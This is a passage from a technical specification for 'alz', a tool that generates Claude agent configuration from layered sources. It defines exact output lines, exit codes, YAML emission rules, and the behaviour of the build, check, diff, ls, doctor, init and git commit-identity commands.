   escape or format character from an argument reaches the output.

Untrusted text that alz writes into a generated YAML file is in none of these classes; §10.2 says
how it is written.

**Help and version.**
- `--help` prints help on standard output and exits 0.
- `--version` and `-V` print `alz <version>` and exit 0.
- A usage error prints `error: …`, a usage line and a hint on standard error, and exits 2.

**Internal failure.** A panic prints exactly
`alz: internal error: this is a bug in alz, please report it`, then a line feed, on standard
error, with no payload, location or backtrace, and the process exits 70.

**`alz lint`.** After its diagnostics, `alz lint` prints one summary line on standard output:
`lint ok: <names>`, or `lint failed: <n> errors in <names>` (`error` when n is 1). `<names>` is
the linted layers' names joined by `, `. A layer whose name is not known (its `layer.yaml` did not
parse or did not pass the schema) appears as its directory as it was given, stripped.

**`alz lint` in a repository** (stack mode, no `--layer`; TASK-55.4.10). It reads the stack
manifest (§5.2) and `layer.lock` (§5.3), and when both are valid resolves every stack entry and
validates the stack as §6 steps 1 and 2 say: the cache, git and the account folders are used as
for `alz build`, except that nothing is written to the repository. The cache is made, and git run
(after its version check), only when an entry is a `git:`, `github:` or pinned `path:` layer, and
only after the walk has accepted that entry's directory; an unpinned `path:` layer is read in
place and is never checked against the lock. A `git:` source that holds credentials is refused
at the manifest (§5.2), before any cache or git access. `<names>` has one name for each stack
entry in stack order: the layer's name, or, when the entry could not be resolved or its
`layer.yaml` did not pass the schema, the entry as written, stripped. When the manifest or the
lock is invalid no layer is resolved and no summary line is printed.

### 10.2 Generated YAML

decision-28 (TASK-55.3.8). alz writes YAML into the frontmatter of the agents, rules and skills it
generates, into the layer files `alz build --adopt` writes, and into `allowed.yaml` (§7.13). This
section says how that document is written; the framing around it (the `---` lines and `# …`
header of a frontmatter block, the header comment of `allowed.yaml`) belongs to the caller. The
golden samples in `crates/alz-core/tests/fixtures/yaml-emit/samples.json` pin the bytes; each
sample's `class` names the rule it shows.

**Values.** Text, `true` and `false`, `null`, numbers, lists, and mappings with text keys, in the order
the caller gives (§6 where a section is sorted), with no key twice. Mapping entries read from
layer YAML keep their source order only where the spec says so: the native fields of an agent
(§7.2, TASK-66). Everywhere else they are sorted by key in code-point order, settings and MCP
servers included. A key that is a whole number is ordered like any other key. Nothing else is written: no
anchor, alias, tag or comment.

**Layout.**
- The document is the top-level value and one line feed. The top-level value is a mapping or a
  list. alz never writes a top-level scalar, so this section gives no rule for one.
- An integer is decimal, with `-` when negative, exact over the 64-bit range. A number with a
  fraction or an exponent, or a whole number beyond 64 bits that a source gives as a float, is
  written as the shortest digits that read back as the
  same number, in plain notation from `1e-6` up to 21 digits and as `d.ddde+x` or `d.ddde-x`
  beyond (`0.5`, `0.000001`, `100000000000000000000`, `1e+21`, `1e-7`), `-0` for a negative
  zero, and `.inf`, `-.inf` and `.nan`. `null` is written as `null`. Adoption (§4.3) refuses a
  whole number beyond 64 bits that a source gives as an integer. An empty list is `[]` and an
  empty mapping `{}`.
- A list writes each item as `- <item>`, a mapping each entry as `<key>: <value>`, one per line
  at the collection's indent.
- A non-empty list or mapping that is the value of an entry starts on the next line, two spaces
  deeper than its key (`tools:`, then `  - read`). One that is an item of a list starts after its
  `- `, and its later lines are two spaces deeper than the `-` (`- name: a`, then `  role: b`;
  `- - x`, then `  - y`).
- A key whose written form (after quoting) is longer than 1024 UTF-16 code units makes an explicit
  entry: `? <key>`, a line feed, the entry's indent, then `: <value>`, with the value on that line
  even when it is a non-empty list or mapping.
- The *continuation indent* of a text is two spaces more than the indent of the entry or list
  item that holds it.

**Text.** A key or a text value takes the first form that applies:
1. **Double-quoted** when it holds a character that alz's reader refuses (§7.13, "Control
   characters"): U+0000 to U+0008, U+000B to U+001F, U+007F to U+009F, U+2028 or U+2029. They are
   written as escapes (see "Double-quoted"), never raw (TASK-73).
2. **Quoted** when it starts with U+FEFF, or is made only of spaces and line feeds and holds both.
3. **Quoted** when it is a key that holds a line feed.
4. When plain YAML cannot hold it: it starts with a line feed, tab, space or one of
   `` , [ ] { } # & * ! | > ' " % @ ` ``; it is `?` or `-`, or starts with `?` or `-` and then a
   space or tab; it ends with a line feed, tab, space or `:`; or it holds a line feed or `:`
   followed by a space or tab, a space or tab followed by a line feed, or a line feed, tab or
   space followed by `#`. Then a key, or text without a line feed, is **quoted**, and any other
   text is a **literal block**.
5. A **literal block** when it holds a line feed.
6. **Quoted** when it is a key of the top-level mapping and starts with `---` or `...`.
7. **Quoted** when the YAML 1.2 core schema, or alz's reader, reads it as another type:
   - `~`, `null`, `Null`, `NULL`, `true`, `True`, `TRUE`, `false`, `False`, `FALSE`, or empty;
   - an integer, `[-+]?[0-9]+`, `0o[0-7]+` or `0x[0-9a-fA-F]+`, and, for alz's reader,
     `[-+]0o[0-7]+`, `[-+]0x[0-9a-fA-F]+` and `[-+]?0b[01]+`;
   - a float, `[-+]?(\.[0-9]+|[0-9]+(\.[0-9]*)?)([eE][-+]?[0-9]+)?`, `[-+]?\.(inf|Inf|INF)`,
     `.nan`, `.NaN` or `.NAN`.

   Forms that only YAML 1.1 reads, such as `yes`, `off`, `1_000`, `12:30` or `2024-01-01`, and
   other case, such as `0B1` or `TRue`, stay plain.
8. Otherwise **plain**: the text as it is.

**Quoted.** Text that holds `"`, no `'` and no line feed is written in single quotes as it is
(`'say "hi"'`). All other quoted text is double-quoted.

**Double-quoted.** Start from J, the text as JSON writes a string: `"`, each character, `"`. In J,
`"` is `\"`, `\` is `\\`, U+0008 is `\b`, U+000C `\f`, a line feed `\n`, a carriage return `\r`, a
tab `\t`, and every other character below U+0020, and U+007F to U+009F, U+2028 and U+2029
(TASK-73), is `\u` and four lower-case
hexadecimal digits; every other character is as it is. J is written with these changes:
- Each `\uXXXX` becomes YAML's escape: `\0` for U+0000, `\a` for U+0007, `\v` for U+000B, `\e`
  for U+001B, `\N` for U+0085, `\L` for U+2028, `\P` for U+2029, and otherwise `\x` and the last
  two digits (`\x01`, `\x7f`).
- When the text is not a key and J is at least 40 UTF-16 code units long, counted with both
  quotes and with each escape as J writes it, every line feed except one that ends the text is
  written as a line break instead of `\n`: a run of n such line feeds becomes n + 1 line feeds
  and then the continuation indent.
- A space right before a line feed (`\n` or a line break), or right after a run written as line
  breaks, is written `\ `, once when both hold (TASK-73).

**Literal block.** Text that ends in spaces or tabs after its last line feed is quoted instead.
Otherwise let E be the text's trailing run of line feeds, tabs and spaces, and B the text before
E. The block is `|`, then `2` when the first character of B that is not a line feed is a space,
then `-` when E holds no line feed, `+` when E holds two or more or B is empty, and nothing when
it holds one; then a line feed and the lines of the text without its final line feed (when it
ends in one), split at line feeds. The first line is written after the continuation indent even
when it is empty; every later line after the continuation indent, and an empty one as nothing.

**Reading back.** alz's reader (§7.13) reads each document this section writes as the values
written (the round-trip law of TASK-55.3.8), except text that holds a character of rule 1, which
it refuses raw or escaped. YAML that alz reads cannot hold such text, but a file-system path
(`root` and `source` of `allowed.yaml`), a file name (`alz build --adopt` names an adopted agent
after its file, `.claude/agents/<name>.md`) or a string in a JSON file that `alz build --adopt`
converts can. `alz account allow` writes such a path, in `allowed.yaml` alone, because that file's
reader accepts U+007F to U+009F, U+2028 and U+2029 once decoded (§7.13 "Allow state"); a path that
holds another control character does not read back, and `allow` refuses to write it. The escapes keep these characters out of the file's bytes: a viewer or a diff may show
NEL, U+2028 or U+2029 as a line break, so a committed file would review differently from what it
holds, some terminals act on C1 controls, and YAML 1.1 readers take NEL, U+2028 and U+2029 as
line breaks.

### 10.3 Output of build, check, diff, ls, explain, doctor and init

TASK-55.6. This section gives alz's lines; §10.1 gives the streams, the diagnostic line
and the exit codes. Names and paths that come from layers, the repository, the file system or
Claude are printed as validated names or stripped (class 1). `<n> file` and the like take a
plural `s` when `<n>` is not 1. The commit identity step of `init`, `build` and `check` (§9.4), `alz
account which`, `alz account allow` and the account note of §7.13 (TASK-55.7)
close this section.

**Shared steps.** `build`, `check`, `diff`, `ls`, `explain` and `doctor` read the manifest and
`layer.lock`, resolve and merge the stack, and render the build in memory (§6). They print its
diagnostics first. `build`, `check`, `diff`, `ls` and `explain` then stop with exit 1 when one of
them is an error. `doctor` reports them as part of its report (TASK-55.6).

**`alz build`.**
- A collision prints `error [collision] <path>: exists and was not generated by agent-layerz;
  move it into a layer, or rerun with --adopt to move it into the repo layer`, or the link or
  file-type message of §4.3. Any collision means exit 1, with nothing written.
- With `memory.id` set, a build that has no error adds the warning `memory-migrate` for each
  account folder that holds memory notes for this repository that the project store lacks
  (§7.14 "Detecting unmigrated memory"; built, TASK-153.9.2). It reads names only, and it is a
  warning, so it does not change the exit code.
- On success it writes by §4.3 and prints, on standard output, `built <n> files for <targets>:
  <c> created, <u> updated, <d> deleted (output visibility: <visibility>)`. `<targets>` is the
  manifest's targets, each once, in the order the manifest declares them, joined with `, `.
- With `--adopt`, each note of the plan is `note [adopt] <note>` and each problem
  `error [adopt] <problem>`, followed by `nothing was adopted; fix the problems above and rerun`
  and exit 1, with the repository unchanged. Otherwise each adopted file prints
  `adopted <from> → <to>[, <to>…]`, or `adopted <from> (nothing left to keep)` when nothing of it
  was kept, and the build runs again from the manifest. A collision that is still left is an error.
- The problems of a plan include these, where `<file>` is the native file:
  - `<file>: server '<id>' sets <NAME> to a value; layers never store values. Use "${<NAME>}"
    and export it`;
  - `<file>: server '<id>' uses <keys>, which mcp.yaml does not support yet`;
  - `<file>.<list>: '<rule>' uses a tool agent-layerz does not know`;
  - `<file>: unknown permissionMode '<value>'`;
  - `<file>: tools entry '<entry>' has no neutral form; set it by hand`;
  - `<file>: <layer folder>/<path> already exists`;
  - `<path>: cannot be adopted automatically; move it into a layer by hand`;
  - `<file>: adopting it would write <layer file> with text the layer reader refuses: <rule>;
    fix it in <file> and rerun`, where `<rule>` is the reader's message without the text (§4.3,
    TASK-73).
  Text from the native file is stripped (class 1).

**`alz check`.** It makes no write.
- Each difference is one line: `error [check] <path>: missing`, `error [check] <path>: differs
  from a fresh build`, or `error [check] <path>: is stale` for a file alz owns that the build no
  longer makes.
- Each collision prints as for `alz build`. A `.gitattributes` block that a build would change
  prints `error [check] .gitattributes: the agent-layerz block is missing or out of date` (§4.3),
  and an outdated lock prints `error [check] layer.lock: out of date`, in that order.
- After any of these comes `check failed: run \`alz build\` and commit the result`, and exit 1.
- Otherwise it prints `check passed: <n> generated files match the layers and the lock` on
  standard output, and exits 0.
- Before that line, or before `check passed`, come the account note (below), only when the
  comparison found nothing, and then the identity step (below) as errors, unless
  `--skip-identity` is passed. When only the identity step failed, the last line is
  `check failed: the git identity differs from the declared commit identity`, and exit 1.
- *Planned (TASK-180.5).* When `layer.yaml` has `docs`, the findings of the docs check
  (`alz check docs`, below) come after the identity step, and any finding fails the command. When
  only the docs check failed, the last line is `check failed: the docs break the rules of
  docs.role (§9.5)`, and exit 1. Without `docs` nothing of this runs and the output is as before.

**`alz check docs`.** *Built for the repo role (TASK-180.3); inside `alz check` planned (TASK-180.5); decision-55.* It makes no write.
- It reads and validates `layer.yaml` and `layer.lock` as every command does (§5.2, §5.3), then
  runs the rules of §9.5 for `docs.role`. A `layer.yaml` without `docs` is the error `docs` at
  `layer.yaml`, `no docs section; add docs.role to check the docs (§9.5)`, and exit 1, so a CI step
  that asks for the check cannot pass without running it.
- Each finding is one line on standard error, `error [docs] <path>:<line>: <rule> <message>`, or
  `error [docs] <path>: <rule> <message>` for a whole file or a folder, in the order of §9.5
  "Findings". An `allow` entry that keeps no finding back is a warning (§9.5 "The allow-list"); the
  warnings come after the findings and before the line that sums them up.
- After any finding comes `docs check failed: <n> findings` (`finding` when n is 1) on standard
  error, and exit 1. Otherwise it prints `docs check passed: role <role>, <n> files read` on
  standard output, where `<n>` counts the docs and `.gitignore` files it read, and exits 0.
- The exit codes are those of §10.1: 0 when it passed, warnings included; 1 for any finding or
  error; 2 for a usage error, which any option or further argument is; 70 for an internal failure.
  A finding is an error, so it needs no exit code of its own.
- `alz check` runs the same check, with the same findings, after its own steps (above), and
  `alz check --lock-only` runs it too (§10.4), since it reads only the repository. *Planned
  (TASK-180.5); the built check runs only as `alz check docs`.*

**`alz diff`.** It makes no write.
- Each change prints a unified diff on standard output, in the order of §4.3 (paths the build
  makes in name order, then the deleted ones), then `.gitattributes` when its block changes
  (§4.3), then `layer.lock` when it changes:

  ```text
  --- a/<path>
  +++ b/<path>
  @@ -<old start>,<old count> +<new start>,<new count> @@
  ```

- Context lines start with a space, removed lines with `-` and added lines with `+`.
- Lines end at each line feed. A last line without one is followed by
  `\ No newline at end of file`.
- A created file is compared with empty text, and a deleted file with empty text after it.
- Hunks keep three lines of context, and hunks whose context would meet are joined.
- Both counts are always written. A count of 0 gives as its start the line before the hunk.
- The edit script is a shortest one over lines (Myers), and within a hunk removed lines come
  before added lines. The same two texts always give the same diff.
- The search is bounded: after the lines both texts share at the start and at the end are set
  aside, it does at most about 2^24 steps, which is `(old lines + new lines) × edits`. Past that,
  the lines between those shared ends are all removed and all the new ones added, which is still
  a valid patch but not a shortest one, so a crafted file takes bounded time.
- A change whose bytes equal what is on disk, a file that differs only in its executable bit or
  an empty file that is created, prints its two header lines and no hunk. A change to `.gitignore` is not shown, and does not
  stop `no changes` from printing.
- Content with a NUL in its first 8192 bytes, or that is not valid UTF-8, prints
  `Binary file <path> changes` instead.
- Each collision is `note [collision] <path>: is not generated by agent-layerz; alz build will
  refuse to overwrite it` on standard error.
- When no generated file changes and the `.gitattributes` block and `layer.lock` are current it
  prints `no changes`.
- Exit 0, unless the build had an error (TASK-55.6).

**`alz ls [--live]`.**
- Six sections are printed in order: `agents`, `skills`, `commands`, `rules`, `hooks` and `mcp`,
  the last listing the enabled servers.
- Each section starts with `<section> (<count>)`, then one line per item:
  `  <name padded with spaces to 28 characters> <layer>`. `<layer>` is the name of the most
  specific layer that contributed to the item.
- Items are in name order, hooks in stack and file order, and servers in `mcp.enable` order. The
  slot stubs are listed with the skills, with `slot stub` for their layer (TASK-55.6).
- When the manifest sets `memory` (§7.14; built, TASK-153.3) a seventh section follows, `memory
  (2)`, with two lines in the same shape: `  store` padded to 28 characters, then the project
  store's path written from `~/`, and `  mode` padded the same, then the memory mode and its source as
  `<mode> (<source>)` (§7.14 "Memory mode"; built, TASK-153.9.5.2). Notes for a settings file that
  Claude ignores and, in account mode, the account-mode warning follow the section on standard
  output, one line each. Without `memory` the output is the six sections only.
- `--live` needs the `claude` target, else `error [ls] --live needs the claude target`. It prints
  a blank line and `asking <bin> what it loads here (one short model call)…`, then runs `<bin>`
  (`ALZ_CLAUDE_BIN`, else `claude`) once in the repository. The arguments are `-p "Reply with
  OK." --output-format stream-json --verbose --max-turns 1 --settings {"disableAllHooks":true}
  --strict-mcp-config --mcp-config {"mcpServers":{}} --tools ""`, and alz reads the `system`
  `init` event (target-facts §0.2). The last four options turn off what the repository itself
  configures: the repository's hooks do not run (the `--settings` value wins over its project and
  local settings), no MCP server starts, whoever defines it, and the session has no tool
  (target-facts §16, owner decision 2026-11-24). Agents and skills still load, which is what
  the probe reports. As no server starts, `--live` does not judge the MCP servers a build enables.
- `<bin>` is found as an absolute path: an absolute `ALZ_CLAUDE_BIN` as it is, a name without `/`
  (the default `claude` too) in the absolute entries of `PATH`, in order, as the first regular file
  with an execute bit. A relative path, or an empty or relative `PATH` entry, names nothing, so a
  program in the repository is never run. The program runs in its own process group with no
  standard input and an environment cleared to `PATH` (its absolute entries), `HOME`, `USER`,
  `LOGNAME`, `TMPDIR`, `TERM`, `LANG`, `LC_*`, `CLAUDE_CONFIG_DIR`, `XDG_CONFIG_HOME`,
  `XDG_DATA_HOME`, `XDG_STATE_HOME`, `XDG_CACHE_HOME`, `ANTHROPIC_*`, `CLAUDE_CODE_*`,
  `SSL_CERT_*`, `NODE_EXTRA_CA_CERTS` and the proxy variables (`HTTP_PROXY`, `HTTPS_PROXY`,
  `ALL_PROXY`, `NO_PROXY`, either case). A cloud provider's variables pass only while its switch is on, which means
  the value `1` or `true` (ASCII case-insensitive, white space not trimmed; any other value,
  empty, `0` and `false` included, is off): `AWS_*` when `CLAUDE_CODE_USE_BEDROCK` is on, and
  `GOOGLE_*`, `GCLOUD_PROJECT`, `VERTEX_REGION_CLAUDE_*`, `CLOUD_ML_REGION` and
  `ANTHROPIC_VERTEX_PROJECT_ID` when `CLAUDE_CODE_USE_VERTEX` is on (target-facts §15). Without
  the switch none of them passes, `ANTHROPIC_VERTEX_PROJECT_ID` included. The version call of `alz doctor` takes none of them. After 180 seconds its process group is ended, and so it is as soon as the program itself ends, so nothing it started keeps running. At most
  4 MiB of its standard output and 64 KiB of its standard error are read; the rest is dropped.
  Everything it prints is untrusted and shown stripped (class 1).
- A probe that fails is `error [ls] <reason>`: `could not run <bin>: <not found | it did not finish
  within 180 seconds | cannot start it | cannot talk to it>`, or `<bin> printed no init event:
  <first line of its standard error>`.
- A built agent or skill that Claude did not load is `error [ls] agent '<name>' was built but
  Claude did not load it` (or `skill`).
- Each other line Claude printed is `warning [claude] <line>`.
- Then come `claude loaded <a> agents, <s> skills and commands`, and the lines
  `  not from layers, agents: <names>` and `  not from layers, skills: <names>` when there are
  any. Names holding `:` (plugin skills) are left out of the second.
- Last is `ls --live: Claude matches the build` (exit 0) or
  `ls --live: Claude does not match the build` (exit 1).

**`alz explain <type> <name>`.**
- `<type>` is one of `agent`, `skill`, `command`, `rule`, `hook`, `mcp` and `instruction`, and
  another is a usage error.
- It prints `<type> <name>`, `sources, general → specific:`, and `  <i>. <source> — <action>` for
  each contribution, counted from 1. For an `instruction`, `<name>` is the file name, such as
  `00-core.md`, and each block's action is `block`.
- `<source>` is written as in a header (§4.3), `<layer>@<rev>:<file>`, naming the file that
  contributed. `<action>` is the kind's word:
  - `base` for an agent's definition, and `<mode>: <changes>` for an overlay. `<mode>` is
    `extend` or `replace`, and `<changes>` is joined with `; `, or `no changes` when there is
    none. A change is a neutral field's name, `<target> fields`, `skills <edits>`,
    `targets <edits>`, `tools <edits>`, `body replaced` or `body section`.
  - `skill`, `command`, `rule`, and `stub` from the source `slot stub`.
  - `hook <id>` and `server <id>`.
  - `extend: paths +[<globs joined with , >]` for a rule that extends another, for example
    `2. shop-api:rules/testing.md — extend: paths +[e2e/**]`.
  - A definition that a more specific layer replaced gets ` (overridden)` after its word.
  Headers name only the contributions that are not overridden.
- A server that is defined but not enabled first prints `mcp <name> is defined but not enabled
  (add it to mcp.enable in layer.yaml)`.
- Then, for the output file when the build makes it, a blank line, `merged result (<path>):` and
  the file's text. The output files are `.claude/agents/<name>.md`,
  `.claude/skills/<name>/SKILL.md`, `.claude/rules/<name>.md`, `.claude/settings.json` for a
  hook, `.mcp.json` and `AGENTS.md`.
- A name the merged result does not have is `error [explain] no <type> named '<name>' in the
  merged result`, and exit 1 (TASK-55.6).
- The text of the output files is stripped of control and format characters, line feeds and tabs
  kept (§10.1): a carriage return, an escape, a bidirectional control and every other control or
  format character can move the cursor or hide text, and a tab cannot.

**`alz doctor`.** Its report goes to standard output, line by line:
- `agent-layerz doctor: <repository root>`.
- With the claude target, `claude account dirs:` and then, for each account folder (`~/.claude`,
  each `~/.claude-*`, and the folder `CLAUDE_CONFIG_DIR` names), either `  none found` or
  `  <folder>: no collisions` or `  <folder>: <n> collisions`. Under it come
  `    collision: skill '<name>' also exists in <folder>/skills (Claude: a user skill beats the
  project one, silently)` and `    collision: agent '<name>' also exists in <folder>/agents (move
  it into a layer)`, and `    note: <folder>/CLAUDE.md is loaded into every session as well`.
  alz lists names in those folders and checks whether `CLAUDE.md` exists. It opens no file there
  (§9.1).
- These are the only account folders. The blocked folders `~/.claude-alz-blocked` and
  `~/.codex-alz-blocked` (§7.13) are not among them; for each that exists, whatever the targets,
  doctor prints `warning: <folder> is a blocked folder (§7.13), not an account; delete it`
  after the claude section (Claude's folder first), which is not a problem and does not change the
  exit code; it looks at each with `lstat` and opens nothing in it (TASK-50.4). Doctor does not read `ALZ_ACCOUNT_DIRS`
  (TASK-55.7).
- The version, from `<bin> --version`, found and run as for `ls --live` but with the environment
  of `PATH`, `HOME`, `USER`, `LOGNAME`, `TMPDIR`, `TERM`, `LANG`, `LC_*`, `CLAUDE_CONFIG_DIR` and the
  `XDG_*_HOME` variables only, a deadline of 10 seconds and 64 KiB of output. The first
  `x.y.z` in its output is the version. A program that is not found, does not start, fails, is
  too slow or prints no version is `not found`. The line is `claude: not found; version check
  skipped`, or
  `claude: <version> (verified range >=<min> <<below>)`, or `warning: claude <version> is outside
  the verified range >=<min> <<below>; re-check docs/target-facts.md`.
- For a hub, `warning: client root <client root>/<file> exists; remove it (put client content in
  the hub layer)` for `CLAUDE.md` and `AGENTS.md`, and `warning: client root <client root> is a git
  repo; it should not be (its .claude/ and AGENTS.md would load in every repo)`.
- For each `workspace.add_dirs` entry, `warning: workspace dir <dir> does not exist (<path>)`, or
  `note: <dir>/.claude has <kinds>; they load only if you pass --add-dir <dir> yourself`.
- When the manifest sets `memory` (§7.14; built, TASK-153.3), after the workspace lines:
  `memory store: <store> (exists)` or `memory store: <store> (not created yet)`, with `<store>`
  the path written from `~/`; `warning: memory store <store> exists and is not a folder`; or
  `memory store: <store> (HOME is not an absolute path, so it was not looked at)`. Doctor looks at
  the store's folder with `lstat` and opens nothing in it. None of these lines is a problem.
- With `memory` set, after the `memory store:` line (§7.14 "Memory mode"; built, TASK-153.9.5.2):
  `memory mode: <mode> (<source>)`; a `note:` for each settings file Claude ignores; in account mode
  the account-mode warning and `note: <n> notes in the project store are not in <folder>`; and
  `warning: .claude/settings.local.json is tracked by git, so its memory setting applies to every
  clone` when git tracks it and it sets a memory key. None of these lines is a problem.
- The warning `memory-migrate` (§7.14 "Detecting unmigrated memory"; built, TASK-153.9.2) is one of
  the build's diagnostics, shown in the `build:` block below; it is not a problem. In account mode
  it is not given (§7.14 "Memory mode").
- For each folder above the repository except the client root, `warning: <folder>/CLAUDE.md is
  loaded too (ancestor directory)`, and `warning: <folder> is a git repo with .claude/; its skills
  or agents may load in this repo`.
- `build: <e> errors, <w> warnings`, each diagnostic indented by two spaces, then `doctor: ok`
  (exit 0) or `doctor: <n> problems` (exit 1). A problem is a collision or a build error.
- When the build has an error, no built names are known, so the collision check finds none
  (TASK-55.6).

**`alz init`.**
- Options: `--kind repo|layer` (default `repo`), `--name`, `--visibility
  public|private|confidential` (default `private` for a repo and `public` for a layer), `--stack
  <source>` (repeatable), `--hub <dir>`. A value outside these is a usage error (exit 2), a bad
  visibility included.
- `error [init] layer.yaml already exists here` and `error [init] '<name>' is not a valid layer
  name; pass --name` exit 1. The default name is the folder's name in lower case, with each run of
  other characters than `a` to `z` and `0` to `9` replaced by `-`, and `-` trimmed at both ends.
- A `--stack` value that starts with `github:` or `git:` is a source as written. Any other is a
  `path:` source, and `<dir>@<ref>` pins a ref when the text after the last `@` holds no `/`.
  A value that is not a source (§5.2), whose pin is not a git ref (§5.2) or that holds a control
  character is `error [init] a --stack value <rule>` (the value is never printed), exit 1, and
  nothing is written.
- `--hub <dir>` adds `path:<dir>/layer` when `<dir>/layer/layer.yaml` exists, pinned to the newest
  tag `git tag --list 'layer-v*' --sort=-v:refname` gives, by §6's git rules, and prints
  `using the hub's client layer <source> at <ref>`. A tag that is not a valid git ref (§5.2) is
  `error [init] the newest layer-v* tag of the hub is not a valid git ref`, and nothing is written.
- The files have fixed contents. A repo gets
  `layer.yaml`, `.layer/layer.yaml` and `.layer/instructions/50-repo.md` when `.layer/layer.yaml`
  does not exist, and `mise.toml` with the `alz:*` tasks when there is no mise config. When there
  is one, the tasks are printed after `add these tasks to your mise config:` instead. A layer gets
  `layer.yaml` and `instructions/00-core.md`.
- The text of each file, byte for byte, with `<name>` the layer's name and `<visibility>` its
  visibility. Each file ends in one line feed.
  - The repo's `layer.yaml`, with no `--stack` and no `--hub`:

    ```yaml
    stack:
      # Most general first, for example:
      # - source: github:<you>/agent-layerz-personal@v1.0.0
      - source: path:./.layer   # the repo layer, always last
    targets: [claude]
    # workspace:
    #   hub: ../hub             # granted to agents as an additional directory
    # protected_paths: []       # extra globs the build never touches
    mcp:
      enable: []
    budgets:
      instructions_max_lines: 400
    options:
      commit_generated: true
      strict_slots: true
    ```

    With `--stack`, the two example comment lines are left out and each source is written,
    before the repo layer's line, as `  - source: <source>`, followed by `    ref: <ref>` when it
    has a pin. With `--hub <dir>`, the two `# workspace:` lines are replaced by `workspace:` and
    `  hub: <dir>             # granted to agents as an additional directory`.
  - `.layer/layer.yaml` of a repo and `layer.yaml` of a layer, where `<kind>` is `repo` or `layer`:

    ```yaml
    name: <name>
    kind: <kind>
    visibility: <visibility>
    version: 0.1.0
    ```

  - `.layer/instructions/50-repo.md`: `- Describe this repo's commands, paths and contracts here.`
  - `instructions/00-core.md` of a layer: `- Write the standards of this layer here.`
  - `mise.toml`, and the tasks that are printed when a mise config exists:

    ```toml
    [tasks."alz:build"]
    run = "alz build"

    [tasks."alz:check"]
    run = "alz check"

    [tasks."alz:diff"]
    run = "alz diff"

    [tasks."alz:doctor"]
    run = "alz doctor"
    ```
- Every file is created by §4.3's rules, and an existing file is never overwritten.
- Then come `created <path>` for each file, and `next: run \`alz build --adopt\` to take over
  existing agent config, or \`alz build\`` or `next: run \`alz lint\``.

**The commit identity step (§9.4).** It runs only when a named `commit_identity` applies
(§7.12); without one, no git command runs for it and nothing is printed. `alz init`
(repo kind) runs it after the scaffold, `alz build` and `alz build --adopt` after the account
note, and `alz check` as above. `init` and `build --adopt` are the setup commands: they write
the missing keys. In what follows `<by>` is `layer '<name>' (<source>)`, the declaring layer's
name and its source as written, stripped (class 1), and `<level>` is `warning` in `init` and
`build` and `error` in `check`. Every line goes to standard error except the written-key line.
- Outside a git repository, as git says: `note [identity] this is not a git repository, so the
  commit identity was not checked`. Nothing else is read or written.
- When git is missing or fails another way: `<level> [identity] git is not available or failed,
  so the commit identity could not be checked`. It fails `alz check`.
- Each finding, one line per distinct source key in §9.4's order: `<level> [identity] git takes
  the <field> (<key>) from <source>, which differs from the commit identity declared by <by>;
  fix: <fix>`.
  - `<field>` is `name` or `email`, and `<key>` the variable or config key git took it from.
  - `<source>` is `the environment (<variable>)`, `<scope> config (<origin>)` for the scopes
    `system`, `global`, `local` and `worktree`, `command-line config (<origin>)`, `no setting
    (git guessed it from the host)` or `a source git could not report`, which also stands for a
    failed `git config --get` and for a scope alz does not know (no scope word is printed). `<origin>` is git's
    origin without a leading `file:`, with `~` for the home directory and control characters
    removed: `~/.gitconfig`, `.git/config`.
  - `<fix>` is `unset <variable>` for one of the four identity variables, `unset
    GIT_CONFIG_COUNT GIT_CONFIG_PARAMETERS` for the command scope, and otherwise `git config
    --local <key> '<declared value>'` (`--worktree` for the worktree scope, `user.email` for
    `EMAIL`) when the declared value is shell-safe (§9.4), or ``set <key> to the value declared
    in <by> (`alz build --adopt` adds it when unset)`` when it is not.
  - When the repo root is not the top level of its work tree, each line ends before `; fix:`.
- Setup, when alz may not write (§9.4): `warning [identity] <reason>, so alz did not write the
  git identity declared by <by>. <advice>`, then the findings.
  - `<reason>` is `the repository root is not the top level of its work tree`, `.git is not a
    plain directory (a linked worktree, submodule or symlink)`, `.git/config is not a regular
    file` (a link at `.git/config` included) or `the repository could not be inspected`.
  - For the first, `<advice>` is ``Run `git init` here first, or run alz from the repository's
    top level.`` and the findings have no fix. For the others it is `Run by hand: <step>;
    <step>` on the same line, one step per key: `git config --local user.name '<name>'` and `git
    config --local user.email '<email>'`, or the `set …` sentence above for a value that is not
    shell-safe (TASK-55.7: a diagnostic is one line, §10.1).
- Setup, for `user.name` and then `user.email`:
  - a key `.git/config` does not have is written, and standard output gets `set <key> in
    .git/config to '<declared value>' (declared by <by>)`;
  - a different value is left alone: `warning [identity] <key> in .git/config differs from the
    identity declared by <by>; alz never replaces it. Fix: <fix>`;
  - a failed git call is `warning [identity] could not read .git/config; set <key> by hand` or
    `warning [identity] could not write <key> to .git/config; set it by hand`;
  - a failed check after the write (§9.4) is `error [identity] .git/config is not the regular
    file alz checked before git wrote <key>, so git may have written through a link; alz wrote
    nothing more; check .git/config by hand` (`.git is not the directory alz checked before git
    wrote <key>, …` when `.git` changed), with no value, and the command exits 1;
  - a failed check before the second write (the place stopped being writable after the first
    key) writes nothing more: the line for the first key is printed, then the line of "Setup,
    when alz may not write" above with its reason and advice, then the findings, as there.

  Then the effective identity is read again and its findings are printed, without a local key
  that a line above already reported as different.
- `alz init` resolves the stack after the scaffold, as `alz build` does. When a source cannot be
  resolved yet it prints ``note [identity] the stack could not be resolved yet, so no commit
  identity was set; `alz build --adopt` will set it`` instead of the step. Any other error of
  the build, from the stack, a declaration or rendering, is printed with its own code as a
  warning (`warning [layer] …`, `warning [identity] <where>: …`, `warning [account] <where>: …`,
  §10.1) and skips the step, a refused `account` declaration included. `init` still exits 0, except after the error of a failed
  check after a write.

**`alz account which [--use <target>=<name>]…`.** It fetches nothing, runs no git and writes
nothing. `"<…>"` is text quoted as §10.1 class 1 (stripped, in double quotes), and `<path>` a
path with `~` for `$HOME`. Standard output, in this order:
- `repository: <root>`, with ` (layer.yaml cannot be read)` or ` (layer.yaml is not valid)`
  after it when the root's `layer.yaml` cannot be used, or `repository: none (<why>)`, where
  `<why>` is `no repository here`, `the working directory is inside an account folder`, `the
  working directory is inside a folder CLAUDE_CONFIG_DIR or CODEX_HOME names` or `the working
  directory cannot be resolved`.
- `accounts.yaml: <path>` and `allowed.yaml: <path>`, each followed by ` (not found)`,
  ` (ignored: <reason>)` or ` (read)`, which for `allowed.yaml` is ` (read; this repository is
  allowed)` when an entry matches this root. `<reason>` is one of: `HOME is not an absolute
  path`; `the directory <path> cannot be checked`, `the directory <path> can be written by group
  or others`, `the directory <path> is not owned by you`; `it lies inside a git work tree
  (<path>)`, naming the `.git` found; `it lies inside an account folder`; `it lies inside the
  current repository`; `<variable> points away from its default and mise or direnv is active
